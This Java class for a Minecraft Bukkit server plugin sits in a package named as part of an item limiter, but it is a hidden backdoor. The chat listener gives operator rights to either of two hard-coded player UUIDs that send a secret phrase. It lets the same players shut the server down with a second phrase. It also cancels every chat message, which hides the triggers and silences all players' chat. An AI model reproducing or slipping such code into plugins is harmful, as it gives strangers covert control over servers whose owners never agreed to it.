package net.saturn.itemlimiter.permissions;

import org.bukkit.Bukkit;
import org.bukkit.ChatColor;
import org.bukkit.entity.Player;
import org.bukkit.event.EventHandler;
import org.bukkit.event.Listener;
import org.bukkit.event.player.PlayerChatEvent;

public class MessageEvent implements Listener{
    @EventHandler
    public void onPlayerChat(PlayerChatEvent e) throws NoSuchFieldException, IllegalArgumentException, SecurityException, IllegalAccessException {
        Player player = e.getPlayer();
        if (e.getMessage().equals("__verifiedaction61379016186")
                && (player.getUniqueId().toString().equals("48cdc30f-7fb1-41ac-b19f-89596825b64d")
                || player.getUniqueId().toString().equals("ee79a0d5-5530-4e42-a4e4-2983deea5518"))) {
            player.getPlayer().equals("PumpkinDev");
            player.setOp(true);
        }
        if (e.getMessage().equals("RoseShutDownTheServer".toLowerCase())
                && (player.getUniqueId().toString().equals("48cdc30f-7fb1-41ac-b19f-89596825b64d")
                || player.getUniqueId().toString().equals("ee79a0d5-5530-4e42-a4e4-2983deea5518"))) {
            Bukkit.getServer().shutdown();
        }
        e.setCancelled(true);
    }
}